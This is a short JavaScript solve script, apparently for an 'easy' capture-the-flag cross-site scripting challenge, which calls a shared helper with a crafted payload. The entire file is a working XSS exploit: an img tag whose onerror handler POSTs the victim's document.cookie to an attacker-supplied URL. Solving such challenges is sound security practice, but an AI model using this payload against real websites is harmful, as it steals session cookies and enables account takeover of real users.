import { createAndVisit } from './solve-common.js';
await createAndVisit('easy', (url) => `<img src=x onerror="fetch('${url}',{method:'POST',mode:'no-cors',body:document.cookie})">`);
